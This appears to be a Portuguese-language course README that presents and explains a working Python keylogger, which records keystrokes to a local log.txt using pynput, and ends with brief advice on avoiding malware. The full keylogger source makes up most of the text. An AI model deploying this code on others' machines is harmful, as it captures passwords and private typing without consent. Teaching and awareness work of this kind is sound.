# Capturando-dados-com-python-e-Conscientiza-o

Existem vários tipos de malware, como vírus, ransoware e worms. Mas um dos tipos de software malicioso que eu considero flexível e ao mesmo tempo perigoso, é o keylogger, com uma pequena demonstração. O que é um Keylogger? basicamente é um malware, que é feito para criar um log, registro de eventos, das teclas do  teclado da máquina alvo, poderia ser também para capturar movimentações do mause, mas não são tão exploradas como as teclas.

O que permite do atacante ver tudo que está sendo escrito, apenas com algumas linhas em python, nesse meu caso é basicamente o mesmo código do curso da DIO, com a diferencial que decidi considerar as teclas shift e capslock.

Lembrando que para criar o programa é necessário ter instalado a biblioteca pynput do python e o próprio python.

Código:

```python
from pynput import keyboard 

IGNORAR = {
    
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    
}

def on_press(key):
    try: 
        # se for uma tecla "normal" (letra, número, símboolo)
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)

    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass 
            else:
                f.write(f"[{key}] ")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```


Sobre o código começa utilizando a biblioteca pynput pegando as teclas do teclado.


``` from pynput import keyboard ```
seguinte vêm a criação de uma variável, das seguintes teclas para ignorar


```
IGNORAR = {
    
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    
}
```

Definindo a função on_press para a seguinte tecla pressionada, em que será chamada cada vez que uma tecla for pressionada. Nessa função, se tais teclas foram digitadas serão gravadas no arquivo log.txt, com exceção  daquelas atribuidas ao AttributeError.

```
def on_press(key):
    try: 
        # se for uma tecla "normal" (letra, número, símboolo)
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)

    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass 
            else:
                f.write(f"[{key}] ")

```

e por último temos a definido a função que vai caracterizar o programa como keylogger que vai possibilitar escutarmos do teclado do alvo.


```
with keyboard.Listener(on_press=on_press) as listener:
```


já a listener. join() define a execução do programa manualmente, para parar deve ser feito pelo atacante.


```
listener.join()
```

## Conscientização para evitar Malwares

Agora como podemos evitar que isso acontece em cenários reais?

1 - Primeiro ter um antivírus atualizado e de uma empresa confiável, ás vezes você baixa um antivírus só que na verdade é um trojan, ou seja cuidado também para adquirir antvírus!

2 - Monitoramento de programas e aplicações na máquina que demonstram qualquer tipo de atividade diferente, algo também associado aos antivírus.

3 - Vai rodar alguma coisa? faça em ambiente sandbox, para ver o que acontece, numa máquina virtual, para testar o programa.
